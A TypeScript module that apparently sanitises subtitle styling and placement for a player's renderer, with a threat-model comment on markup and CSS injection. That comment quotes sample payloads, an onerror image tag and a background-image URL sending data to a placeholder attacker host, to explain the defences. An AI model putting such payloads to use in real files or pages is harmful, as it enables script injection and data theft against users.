/*
 * The rendering boundary for untrusted subtitle data.
 *
 * ## The threat model (§ 68)
 *
 * A subtitle file is a text file the user downloaded, and nothing about the
 * player's own trust level applies to its contents. Three concrete attacks
 * matter, and each has a different fix:
 *
 *  1. **Markup injection.** An `.ass` or `.vtt` file can contain
 *     `<img src=x onerror=…>`, `<script>`, or an `<iframe>` pointing at a local
 *     file. Rendering cue text through `innerHTML` — the natural shortcut for a
 *     renderer that already received "markup" from the parser — executes it.
 *     In a browser that is an XSS against the app's origin; inside a Tauri
 *     WebView, whose origin can reach the local filesystem and the IPC bridge,
 *     it is worse than that. Fix: cue text never becomes HTML. `@luma/subtitles`
 *     hands over a *segment tree* of plain strings, and this package renders
 *     that tree through React, which escapes every string it renders. There is
 *     no `dangerouslySetInnerHTML` anywhere in this package, and there must
 *     never be one.
 *
 *  2. **CSS injection.** ASS override tags (`\c&H…&`, `\fn…`, `\fs…`) and
 *     WebVTT `<font>`/`<c>` carry styling from the file. If a renderer
 *     interpolates those into a `style` attribute as text, the file controls
 *     CSS: `background-image: url(https://attacker/?data=…)` exfiltrates
 *     whatever the selector can read, an absolutely-positioned overlay can
 *     spoof the app's own chrome, and a huge `font-size` can push the real
 *     controls off screen. Fix: never interpolate a string from a file into a
 *     style. Take the *structured* value the sanitizer produced, validate it
 *     here against a closed set, and rebuild the CSS from constants. A colour
 *     that fails validation is dropped, not escaped — there is no correct
 *     escaping for a value whose grammar is "anything CSS accepts".
 *
 *  3. **Nothing else reaches the DOM.** A subtitle file also carries arbitrary
 *     identifiers (WebVTT `<c.classname>`/`<v Speaker>`, cue ids, ASS style
 *     names). Those are reflected into `data-*` attributes and the `lang`
 *     attribute at most — never into `class`, never into an element name, never
 *     into an event handler, never into a URL. Two independent things make that
 *     safe: the sanitizer only emits a `class`/`voice`/`lang` segment when its
 *     name matched a short `[A-Za-z0-9_.-]`-ish pattern (so no quotes, angle
 *     brackets or whitespace to break out with), and React escapes the value
 *     regardless. `lang` is the one that also has to be *meaningful* rather
 *     than merely safe — browsers use it to pick a font — so it is re-checked
 *     here as a well-formed-looking tag rather than passed through as
 *     decoration.
 *
 * ## Why validate again, when the parser already did
 *
 * `@luma/subtitles` validates at parse time and is the single source of truth
 * for what a colour or a font family may be — `isSafeColorValue` below is that
 * package's own predicate, imported rather than re-implemented, so the two
 * cannot drift. Re-checking at the render call site is not redundancy for its
 * own sake: a `SubtitleSegment` is also reachable from a persisted cache, a
 * worker boundary, or a hand-built cue in a test or a story, and a renderer
 * that is only safe when fed parser output is a renderer that is one
 * serialisation format away from being unsafe. The check is one regex per
 * styled segment, on a path that runs a handful of times per second.
 */

import { isSafeColorValue } from "@luma/subtitles";

import type { SubtitleAlignment } from "@luma/subtitles";

/**
 * Font family names the renderer will apply.
 *
 * Deliberately the same grammar `@luma/subtitles` enforces for a `\fn` tag: a
 * leading alphanumeric, then letters, digits, spaces and the punctuation real
 * font names use. Everything a CSS-injection payload needs is absent — `(`, `)`,
 * `;`, `:`, `/`, `\`, `"`, and any control character — so the value cannot open
 * a function, close a declaration, or start a URL.
 *
 * The tighter-than-necessary shape is the point. `font-family` accepts a
 * comma-separated list and quoted names, so a general validator would have to
 * admit quoting rules and escapes; admitting them would mean admitting the
 * characters those rules need.
 *
 * This is a re-declaration, not a new grammar: `@luma/subtitles` enforces
 * exactly this pattern when it builds a `font` segment, but keeps the constant
 * private. The two are deliberately character-for-character identical, and if
 * that package ever widens its pattern this one should stay narrow — a name
 * that fails here is dropped, not escaped, so the failure mode is a subtitle
 * rendering in the default font rather than a security hole.
 */
const SAFE_FONT_FAMILY = /^[A-Za-z0-9][A-Za-z0-9 _.,'+-]{0,63}$/;

/**
 * A language tag, as a `<lang>` segment may carry.
 *
 * Checked here for a different reason than the other two: a `lang` attribute
 * cannot inject anything through React, but an unbounded string in it would be
 * a way to make the browser do work (font fallback searches every declared
 * language) and to make the accessible name nonsense. This is the shape a BCP47
 * tag has, and the shape `@luma/subtitles` already required.
 */
const SAFE_LANGUAGE_TAG = /^[A-Za-z0-9][A-Za-z0-9-]{0,34}$/;

/** A language tag safe to put in a `lang` attribute, or `undefined`. */
export function safeSubtitleLanguage(value: string | undefined): string | undefined {
  if (value === undefined) return undefined;
  return SAFE_LANGUAGE_TAG.test(value) ? value : undefined;
}

/**
 * A colour that is safe to put in a CSS declaration, or `undefined`.
 *
 * Returning `undefined` rather than a fallback string is deliberate: the caller
 * renders the segment *without* the property, so the text inherits the track's
 * colour. Falling back to a hard-coded colour would make an unparseable value
 * look like a deliberate choice.
 */
export function safeSubtitleColor(value: string | undefined): string | undefined {
  if (value === undefined) return undefined;
  return isSafeColorValue(value) ? value : undefined;
}

/** A font family that is safe to put in a CSS declaration, or `undefined`. */
export function safeSubtitleFontFamily(value: string | undefined): string | undefined {
  if (value === undefined) return undefined;
  return SAFE_FONT_FAMILY.test(value) ? value : undefined;
}

/** Horizontal edge an alignment sits against. */
export type SubtitleHorizontal = "left" | "center" | "right";

/** Vertical band an alignment sits in. */
export type SubtitleVertical = "top" | "middle" | "bottom";

export interface SubtitlePlacement {
  readonly horizontal: SubtitleHorizontal;
  readonly vertical: SubtitleVertical;
}

/**
 * Split one of the nine alignments into the two axes the layout needs.
 *
 * A `switch` over the union rather than `alignment.split("-")`: the split
 * returns `string[]`, which would have to be cast to be used, and a cast is
 * exactly where `"bottom-center"` and a future `"bottom-center-far"` would stop
 * being told apart. Every branch here is a literal from a closed set, so the
 * result of this function is never a value a file supplied — only ever one of
 * the six literals below.
 */
export function subtitlePlacement(alignment: SubtitleAlignment): SubtitlePlacement {
  switch (alignment) {
    case "bottom-left":
      return { horizontal: "left", vertical: "bottom" };
    case "bottom-center":
      return { horizontal: "center", vertical: "bottom" };
    case "bottom-right":
      return { horizontal: "right", vertical: "bottom" };
    case "middle-left":
      return { horizontal: "left", vertical: "middle" };
    case "middle-center":
      return { horizontal: "center", vertical: "middle" };
    case "middle-right":
      return { horizontal: "right", vertical: "middle" };
    case "top-left":
      return { horizontal: "left", vertical: "top" };
    case "top-center":
      return { horizontal: "center", vertical: "top" };
    case "top-right":
      return { horizontal: "right", vertical: "top" };
  }
}

/**
 * The subset of `CSSProperties` a subtitle layer positions itself with.
 *
 * Not re-exported as `CSSProperties` because the fields are the ones this
 * package is willing to write, and a wider type would let a caller add a
 * property the layout does not expect.
 */
export interface SubtitlePlacementStyle {
  readonly justifyContent: "flex-start" | "center" | "flex-end";
  readonly alignItems: "flex-start" | "center" | "flex-end";
  /**
   * Which vertical band the layer sits in.
   *
   * Carried on the result rather than recomputed by the caller, because the
   * caller would recompute it from the same alignment and the two answers could
   * drift — the padding below is on exactly one edge, and a caller that picked
   * the other edge would anchor every bottom subtitle to the top of the frame.
   */
  readonly vertical: SubtitleVertical;
  /** Padding on the anchored edge, as a percentage of the box height. */
  readonly paddingBlockStart?: string;
  readonly paddingBlockEnd?: string;
}

const HORIZONTAL_POSITION: Readonly<Record<SubtitleHorizontal, "flex-start" | "center" | "flex-end">> =
  {
    left: "flex-start",
    center: "center",
    right: "flex-end",
  };

const VERTICAL_POSITION: Readonly<Record<SubtitleVertical, "flex-start" | "center" | "flex-end">> = {
  top: "flex-start",
  middle: "center",
  bottom: "flex-end",
};

/** Percentages of the box height a subtitle may be nudged by. */
export const SUBTITLE_VERTICAL_OFFSET_MIN = 0;
export const SUBTITLE_VERTICAL_OFFSET_MAX = 50;

/**
 * Where a layer sits and how far it is nudged off its edge.
 *
 * The offset is clamped, not validated-and-dropped. It arrives from a style the
 * user chose through a slider, so an out-of-range value is a rounding artefact
 * or a hand-edited setting rather than an attack; clamping keeps the subtitle
 * on screen, where dropping the whole declaration would silently ignore the
 * user's own preference. `NaN` clamps to the minimum, which is the state the
 * user gets by dragging the slider to the bottom edge — the least surprising
 * destination for a number that means nothing.
 */
export function subtitlePlacementStyle(
  placement: SubtitlePlacement,
  verticalOffset: number,
): SubtitlePlacementStyle {
  const offset = Number.isFinite(verticalOffset)
    ? Math.min(Math.max(verticalOffset, SUBTITLE_VERTICAL_OFFSET_MIN), SUBTITLE_VERTICAL_OFFSET_MAX)
    : SUBTITLE_VERTICAL_OFFSET_MIN;
  const inset = `${offset}%`;

  return {
    justifyContent: HORIZONTAL_POSITION[placement.horizontal],
    alignItems: VERTICAL_POSITION[placement.vertical],
    vertical: placement.vertical,
    // The offset is applied to the edge the band is anchored to, so a
    // bottom-aligned line moves up and a top-aligned line moves down. Applying
    // one edge's padding to both would pin one half of the nine alignments to
    // the wrong side of the frame.
    ...(placement.vertical === "top"
      ? { paddingBlockStart: inset }
      : placement.vertical === "bottom"
        ? { paddingBlockEnd: inset }
        : {}),
  };
}
